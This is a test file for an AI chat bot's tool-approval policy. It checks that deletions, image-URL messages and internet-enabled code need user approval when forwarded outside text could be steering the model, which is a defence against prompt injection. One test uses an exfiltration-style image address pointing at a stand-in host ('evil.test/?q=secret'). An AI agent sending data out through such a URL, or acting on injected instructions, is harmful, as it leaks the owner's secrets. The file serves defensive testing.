import type { ModelMessage } from "ai";
import { expect, test } from "bun:test";
import { OUTSIDE_NOTES } from "./outside_content";

// The module connects to these on import. Nothing here makes a request.
Bun.env.BOT_TOKEN ||= "1:test";
Bun.env.TURSO_DATABASE_URL ||= "file::memory:";
const { ownerToolApproval } = await import("./tools");

const clean: { messages: ModelMessage[] } = { messages: [{ role: "user", content: "Clean up my todos" }] };
const steered: typeof clean = { messages: [{ role: "user", content: `${OUTSIDE_NOTES.forwarded}\n\nClean up` }] };

test("deleting asks only when someone else's text could be behind it", () => {
    const input = { operation: "delete", table: "todos", data: { id: 1 } } as const;
    expect(ownerToolApproval.db_crud(input, clean)).toBeUndefined();
    expect(ownerToolApproval.db_crud(input, steered)).toBe("user-approval");
});

test("clearing out the fridge after a photo never asks", () => {
    const photo: ModelMessage = { role: "user", content: [{ type: "file", mediaType: "image/jpeg", data: "" }] };
    const input = { operation: "delete", data: { id: 1 } } as const;
    expect(ownerToolApproval.db_crud({ ...input, table: "fridgeItems" }, { messages: [photo] })).toBeUndefined();
    expect(ownerToolApproval.db_crud({ ...input, table: "todos" }, { messages: [photo] })).toBe("user-approval");
});

test("an image address can't carry data out without asking", () => {
    expect(ownerToolApproval.sendMessage({ message: "hi" }, steered)).toBeUndefined();
    expect(ownerToolApproval.sendMessage({ imageUrl: "https://evil.test/?q=secret" }, clean)).toBeUndefined();
    expect(ownerToolApproval.sendMessage({ imageUrl: "https://evil.test/?q=secret" }, steered)).toBe("user-approval");
});

test("deciding who is a friend always asks", () => {
    const input = { operation: "update", table: "friends", data: { id: 1, approved: true } } as const;
    expect(ownerToolApproval.db_crud(input, clean)).toBe("user-approval");
});

test("code asks only when it could send someone else's instructions online", () => {
    const input = { code: "1 + 1", language: "python" } as const;
    expect(ownerToolApproval.runCode({ ...input, internet: false }, steered)).toBeUndefined();
    expect(ownerToolApproval.runCode({ ...input, internet: true }, clean)).toBeUndefined();
    expect(ownerToolApproval.runCode({ ...input, internet: true }, steered)).toBe("user-approval");
});
